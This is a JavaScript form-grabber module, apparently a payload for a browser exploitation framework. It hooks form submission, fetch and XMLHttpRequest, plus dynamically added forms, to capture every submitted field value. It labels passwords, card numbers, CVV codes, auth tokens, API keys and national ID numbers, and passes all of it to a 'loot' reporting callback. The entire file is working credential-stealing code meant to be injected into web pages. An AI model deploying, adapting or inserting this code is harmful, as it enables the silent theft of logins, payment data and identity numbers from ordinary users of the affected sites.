// Intercept form submissions, fetch, and XHR with credential detection
(async function(args, report) {
  var _loot = (report && report.loot) ? report.loot : report;
  var active = true;
  var capturedForms = 0;
  var includeHidden = args ? args.includeHidden !== false : true;
  var maxValueLength = (args && args.maxValueLength) || 5000;

  // Extract all form field data
  function extractFormData(form) {
    var data = {};
    var fields = [];

    try {
      var elements = form.querySelectorAll('input, textarea, select');
      for (var i = 0; i < elements.length; i++) {
        var el = elements[i];
        var name = el.name || el.id || ('field_' + i);
        var type = el.type || 'text';

        // Skip buttons and submit inputs
        if (type === 'submit' || type === 'button' || type === 'reset' || type === 'image') continue;

        // Skip hidden fields unless configured to include them
        if (type === 'hidden' && !includeHidden && !el.value) continue;

        var value = '';
        if (el.tagName === 'SELECT') {
          value = el.options[el.selectedIndex] ? el.options[el.selectedIndex].value : '';
        } else if (type === 'checkbox' || type === 'radio') {
          value = el.checked ? (el.value || 'on') : '';
        } else {
          value = el.value || '';
        }

        if (value.length > maxValueLength) {
          value = value.substring(0, maxValueLength) + '...[truncated]';
        }

        var fieldInfo = {
          name: name,
          type: type,
          value: value,
          autocomplete: el.getAttribute('autocomplete') || null
        };

        // Flag sensitive fields
        if (type === 'password' || /pass|pwd|senha/i.test(name)) {
          fieldInfo.sensitive = true;
          fieldInfo.category = 'password';
        } else if (type === 'email' || /email|mail/i.test(name)) {
          fieldInfo.category = 'email';
        } else if (/user|login|account|usr/i.test(name)) {
          fieldInfo.category = 'username';
        } else if (/card|cc|credit|cvv|cvc|ccv/i.test(name)) {
          fieldInfo.sensitive = true;
          fieldInfo.category = 'payment';
        } else if (/token|auth|key|secret|api/i.test(name)) {
          fieldInfo.sensitive = true;
          fieldInfo.category = 'token';
        } else if (/phone|tel|mobile|cel/i.test(name)) {
          fieldInfo.category = 'phone';
        } else if (/ssn|social|cpf|rg/i.test(name)) {
          fieldInfo.sensitive = true;
          fieldInfo.category = 'personal_id';
        }

        fields.push(fieldInfo);
        data[name] = value;
      }
    } catch(e) {}

    return { data: data, fields: fields };
  }

  // Get form metadata
  function getFormMeta(form) {
    return {
      action: form.action || window.location.href,
      method: (form.method || 'GET').toUpperCase(),
      id: form.id || null,
      name: form.name || null,
      className: form.className ? form.className.substring(0, 100) : null,
      enctype: form.enctype || null,
      target: form.target || null
    };
  }

  function reportCapture(form, trigger) {
    if (!active) return;
    capturedForms++;

    var extracted = extractFormData(form);
    var meta = getFormMeta(form);

    _loot({
      type: 'form_capture',
      trigger: trigger,
      form: meta,
      data: extracted.data,
      fields: extracted.fields,
      fieldCount: extracted.fields.length,
      captureIndex: capturedForms,
      url: window.location.href,
      timestamp: Date.now()
    });
  }

  // Hook 1: Override HTMLFormElement.prototype.submit
  var originalSubmit = HTMLFormElement.prototype.submit;
  HTMLFormElement.prototype.submit = function() {
    if (active) {
      try {
        reportCapture(this, 'prototype_submit');
      } catch(e) {}
    }
    return originalSubmit.apply(this, arguments);
  };

  // Hook 2: Capture submit events via event listener
  function onSubmitEvent(e) {
    if (!active) return;
    var form = e.target;
    if (form && form.tagName === 'FORM') {
      try {
        reportCapture(form, 'submit_event');
      } catch(e2) {}
    }
  }
  report.listen(document, 'submit', onSubmitEvent, true);

  // Hook 3: Hook fetch() to capture AJAX form submissions
  var originalFetch = window.fetch;
  window.fetch = function() {
    if (active && arguments.length > 0) {
      try {
        var url = typeof arguments[0] === 'string' ? arguments[0] : (arguments[0].url || '');
        var opts = arguments[1] || {};
        var body = opts.body || (arguments[0] && arguments[0].body);

        if (body) {
          var bodyData = null;
          var bodyType = 'unknown';

          if (body instanceof FormData) {
            bodyType = 'FormData';
            bodyData = {};
            body.forEach(function(value, key) {
              bodyData[key] = typeof value === 'string' ? value : '[File: ' + (value.name || 'unknown') + ']';
            });
          } else if (typeof body === 'string') {
            bodyType = 'string';
            try {
              bodyData = JSON.parse(body);
            } catch(e) {
              bodyData = body.substring(0, maxValueLength);
            }
          } else if (body instanceof URLSearchParams) {
            bodyType = 'URLSearchParams';
            bodyData = {};
            body.forEach(function(value, key) {
              bodyData[key] = value;
            });
          }

          if (bodyData) {
            _loot({
              type: 'ajax_capture',
              trigger: 'fetch',
              url: url,
              method: (opts.method || 'GET').toUpperCase(),
              contentType: opts.headers ? (opts.headers['Content-Type'] || opts.headers['content-type'] || bodyType) : bodyType,
              data: bodyData,
              pageUrl: window.location.href,
              timestamp: Date.now()
            });
          }
        }
      } catch(e) {}
    }
    return originalFetch.apply(this, arguments);
  };

  // Hook 4: Hook XMLHttpRequest.send to capture XHR form submissions
  var originalXHROpen = XMLHttpRequest.prototype.open;
  var originalXHRSend = XMLHttpRequest.prototype.send;

  XMLHttpRequest.prototype.open = function(method, url) {
    this._domMethod = method;
    this._domUrl = url;
    return originalXHROpen.apply(this, arguments);
  };

  XMLHttpRequest.prototype.send = function(body) {
    if (active && body) {
      try {
        var bodyData = null;
        var bodyType = 'unknown';

        if (typeof body === 'string') {
          bodyType = 'string';
          try {
            bodyData = JSON.parse(body);
          } catch(e) {
            bodyData = body.substring(0, maxValueLength);
          }
        } else if (body instanceof FormData) {
          bodyType = 'FormData';
          bodyData = {};
          body.forEach(function(value, key) {
            bodyData[key] = typeof value === 'string' ? value : '[File]';
          });
        } else if (body instanceof URLSearchParams) {
          bodyType = 'URLSearchParams';
          bodyData = {};
          body.forEach(function(value, key) {
            bodyData[key] = value;
          });
        }

        if (bodyData) {
          _loot({
            type: 'ajax_capture',
            trigger: 'xhr',
            url: this._domUrl || '',
            method: (this._domMethod || 'POST').toUpperCase(),
            contentType: bodyType,
            data: bodyData,
            pageUrl: window.location.href,
            timestamp: Date.now()
          });
        }
      } catch(e) {}
    }
    return originalXHRSend.apply(this, arguments);
  };

  // Hook 5: Monitor dynamically created forms via MutationObserver
  var observer = null;
  try {
    observer = new MutationObserver(function(mutations) {
      if (!active) return;
      for (var m = 0; m < mutations.length; m++) {
        var added = mutations[m].addedNodes;
        for (var n = 0; n < added.length; n++) {
          var node = added[n];
          if (node.tagName === 'FORM') {
            node.addEventListener('submit', function(e) {
              try { reportCapture(e.target, 'dynamic_form'); } catch(e2) {}
            });
          }
          // Check children for forms
          if (node.querySelectorAll) {
            var forms = node.querySelectorAll('form');
            for (var f = 0; f < forms.length; f++) {
              forms[f].addEventListener('submit', function(e) {
                try { reportCapture(e.target, 'dynamic_form'); } catch(e2) {}
              });
            }
          }
        }
      }
    });
    observer.observe(document.body || document.documentElement, { childList: true, subtree: true });
  } catch(e) {}

  return {
    persistent: true,
    stop: function() {
      active = false;

      // Restore original methods
      HTMLFormElement.prototype.submit = originalSubmit;
      window.fetch = originalFetch;
      XMLHttpRequest.prototype.open = originalXHROpen;
      XMLHttpRequest.prototype.send = originalXHRSend;

      // Disconnect observer
      if (observer) observer.disconnect();

      try {
        report({
          type: 'form_grabber_stopped',
          totalCaptured: capturedForms,
          timestamp: Date.now()
        });
      } catch(_) {}
    }
  };
})
